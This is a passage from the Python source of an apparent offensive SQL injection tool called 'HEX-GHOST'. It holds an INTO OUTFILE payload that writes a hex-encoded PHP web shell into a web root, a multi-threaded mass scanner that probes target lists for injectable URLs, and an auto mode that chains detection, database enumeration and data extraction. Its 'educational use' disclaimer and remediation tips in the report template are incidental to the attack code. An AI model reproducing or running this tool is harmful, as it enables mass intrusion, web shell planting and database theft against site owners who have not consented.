        hex_shell = php_shell.encode('hex') if hasattr(php_shell, 'encode') else php_shell.hex()
        
        alt_payload = f"' UNION SELECT 0x{hex_shell},2,3 INTO OUTFILE '/var/www/html/b374k.php'--"
        
        try:
            test_url = self.target_url.replace("=1", f"={alt_payload}")
            response = requests.get(test_url, headers=random.choice(self.headers_list), timeout=10, verify=False)
            self.print_status("Alternative payload executed", "info")
        except:
            self.print_status("Alternative payload failed", "error")

    def module_mass_scanner(self):
        self.print_status("Mass SQLi Scanner Module", "info")
        
        targets_file = self.get_input("Enter path to targets file (one URL per line)")
        
        if not os.path.exists(targets_file):
            self.print_status("File not found", "error")
            return
        
        with open(targets_file, 'r') as f:
            targets = [line.strip() for line in f if line.strip()]
        
        self.print_status(f"Loaded {len(targets)} targets", "info")
        
        results = []
        
        def scan_target(target):
            try:
                # Simple test with basic payload
                test_url = target + "'"
                response = requests.get(test_url, headers=random.choice(self.headers_list), timeout=5, verify=False)
                
                error_patterns = [r"SQL", r"MySQL", r"PostgreSQL", r"Syntax"]
                for pattern in error_patterns:
                    if re.search(pattern, response.text, re.IGNORECASE):
                        return (target, "VULNERABLE")
                
                return (target, "NOT VULNERABLE")
                
            except:
                return (target, "ERROR")
        
        # Multi-threaded scanning
        with ThreadPoolExecutor(max_workers=10) as executor:
            futures = [executor.submit(scan_target, target) for target in targets]
            
            for future in as_completed(futures):
                target, status = future.result()
                if status == "VULNERABLE":
                    self.print_status(f"VULNERABLE: {target}", "success")
                    results.append(f"{target} - VULNERABLE")
                else:
                    self.print_status(f"{status}: {target}", "debug")
        
        # Save results
        if results:
            output_file = f"sqli_results_{int(time.time())}.txt"
            with open(output_file, 'w') as f:
                f.write("\n".join(results))
            self.print_status(f"Results saved to {output_file}", "success")

    def module_settings(self):
        self.print_status("Settings & Configuration", "info")
        
        settings_menu = f"""
{Colors.BRIGHT_CYAN}Settings Menu:{Colors.RESET}
{Colors.BRIGHT_GREEN}[1]{Colors.RESET} Change Request Timeout (Current: 10s)
{Colors.BRIGHT_GREEN}[2]{Colors.RESET} Toggle SSL Verification (Current: Off)
{Colors.BRIGHT_GREEN}[3]{Colors.RESET} Set Custom User-Agent
{Colors.BRIGHT_GREEN}[4]{Colors.RESET} Add Custom Headers
{Colors.BRIGHT_GREEN}[5]{Colors.RESET} Configure Proxy
{Colors.BRIGHT_GREEN}[6]{Colors.RESET} View Current Configuration
{Colors.BRIGHT_GREEN}[0]{Colors.RESET} Back to Main Menu
"""
        print(settings_menu)
        
        choice = self.get_input("Select option")
        
        if choice == '1':
            timeout = self.get_input("Enter timeout in seconds")
            if timeout.isdigit():
                self.print_status(f"Timeout set to {timeout} seconds", "success")
        
        elif choice == '2':
            ssl_verify = self.get_input("Enable SSL verification? (y/n)")
            if ssl_verify.lower() == 'y':
                self.print_status("SSL verification enabled", "success")
            else:
                self.print_status("SSL verification disabled", "success")
        
        elif choice == '3':
            user_agent = self.get_input("Enter custom User-Agent")
            if user_agent:
                self.headers_list[0]['User-Agent'] = user_agent
                self.print_status("User-Agent updated", "success")
        
        elif choice == '6':
            self.print_status("Current Configuration:", "info")
            self.print_status(f"Target URL: {self.target_url}", "info")
            self.print_status(f"Injection Type: {self.injection_type}", "info")
            self.print_status(f"Database: {self.current_db}", "info")
            self.print_status(f"Tables Found: {len(self.tables)}", "info")
        
        self.get_input("Press Enter to continue")

    def module_reports(self):
        self.print_status("Report Generation Module", "info")
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        report_file = f"hexghost_report_{timestamp}.txt"
        
        report_content = f"""
HEX-GHOST SQLI Scan Report
==========================
Scan Date: {datetime.now().strftime("%Y-%m-%d %H:%M:%S")}
Tool Version: {self.version}

TARGET INFORMATION
------------------
Target URL: {self.target_url}
Vulnerable Parameters: {', '.join(self.vulnerable_params)}
Injection Type: {self.injection_type}

DATABASE INFORMATION
-------------------
Current Database: {self.current_db}
Current User: {self.current_user}
Tables Found: {len(self.tables)}

EXTRACTED DATA
--------------
{chr(10).join(self.data_dumped)}

VULNERABILITY DETAILS
---------------------
SQL Injection Type: {self.injection_type}
Payloads Used: Multiple from HEX-GHOST database
Risk Level: CRITICAL

RECOMMENDATIONS
---------------
1. Use prepared statements with parameterized queries
2. Implement proper input validation
3. Apply the principle of least privilege
4. Use Web Application Firewall (WAF)
5. Regular security testing and code reviews

DISCLAIMER
----------
This report is for educational and authorized security testing purposes only.
Unauthorized testing is illegal and unethical.
"""
        
        with open(report_file, 'w') as f:
            f.write(report_content)
        
        self.print_status(f"Report saved to {report_file}", "success")
        
        # Also generate HTML report
        html_file = f"hexghost_report_{timestamp}.html"
        html_content = f"""
<!DOCTYPE html>
<html>
<head>
    <title>HEX-GHOST SQLI Report</title>
    <style>
        body {{ font-family: Arial, sans-serif; margin: 40px; background: #0a0a0a; color: #00ffff; }}
        .header {{ background: #1a1a1a; padding: 20px; border-radius: 10px; }}
        .section {{ background: #2a2a2a; padding: 15px; margin: 10px 0; border-radius: 5px; }}
        .vulnerable {{ color: #ff5555; font-weight: bold; }}
        .info {{ color: #55ff55; }}
        .warning {{ color: #ffff55; }}
    </style>
</head>
<body>
    <div class="header">
        <h1>HEX-GHOST SQL Injection Report</h1>
        <p>Generated: {datetime.now().strftime("%Y-%m-%d %H:%M:%S")}</p>
    </div>
    
    <div class="section">
        <h2>Target Information</h2>
        <p><strong>URL:</strong> {self.target_url}</p>
        <p><strong>Status:</strong> <span class="vulnerable">VULNERABLE</span></p>
        <p><strong>Injection Type:</strong> {self.injection_type}</p>
    </div>
    
    <div class="section">
        <h2>Database Information</h2>
        <p><strong>Database:</strong> {self.current_db}</p>
        <p><strong>User:</strong> {self.current_user}</p>
        <p><strong>Tables Found:</strong> {len(self.tables)}</p>
    </div>
    
    <div class="section">
        <h2>Recommendations</h2>
        <ul>
            <li>Use parameterized queries</li>
            <li>Implement input validation</li>
            <li>Apply least privilege principle</li>
            <li>Deploy WAF protection</li>
            <li>Regular security audits</li>
        </ul>
    </div>
</body>
</html>
"""
        
        with open(html_file, 'w') as f:
            f.write(html_content)
        
        self.print_status(f"HTML report saved to {html_file}", "success")
        self.get_input("Press Enter to continue")

    def run(self):
        while True:
            try:
                self.print_banner()
                self.print_menu()
                
                choice = self.get_input("Select module")
                
                if choice == '0':
                    self.print_status("Exiting HEX-GHOST... Stay ethical!", "info")
                    break
                
                elif choice == '1':
                    self.module_target_config()
                elif choice == '2':
                    self.module_automated_testing()
                elif choice == '3':
                    self.module_database_enumeration()
                elif choice == '4':
                    self.module_union_attacks()
                elif choice == '5':
                    self.module_blind_sqli()
                elif choice == '6':
                    self.module_waf_bypass()
                elif choice == '7':
                    self.module_data_extraction()
                elif choice == '8':
                    self.module_shell_upload()
                elif choice == '9':
                    self.module_mass_scanner()
                elif choice == '10':
                    self.module_settings()
                elif choice == '11':
                    self.module_reports()
                else:
                    self.print_status("Invalid choice", "error")
                
                if choice != '0':
                    self.get_input("Press Enter to continue")
                    
            except KeyboardInterrupt:
                self.print_status("\nInterrupted by user", "warning")
                confirm = self.get_input("Exit HEX-GHOST? (y/n)")
                if confirm.lower() == 'y':
                    break
            except Exception as e:
                self.print_status(f"Error: {str(e)}", "error")
                time.sleep(2)

def main():
    tool = HexGhost()
    
    # Parse command line arguments
    parser = argparse.ArgumentParser(description='HEX-GHOST Advanced SQL Injection Tool')
    parser.add_argument('-u', '--url', help='Target URL')
    parser.add_argument('-p', '--param', help='Parameter to test')
    parser.add_argument('--auto', action='store_true', help='Auto mode')
    
    args = parser.parse_args()
    
    if args.url:
        tool.target_url = args.url
        if args.auto:
            tool.module_automated_testing()
            if tool.injection_type:
                tool.module_database_enumeration()
                tool.module_data_extraction()
            sys.exit(0)
    
    tool.run()

if __name__ == "__main__":
    main()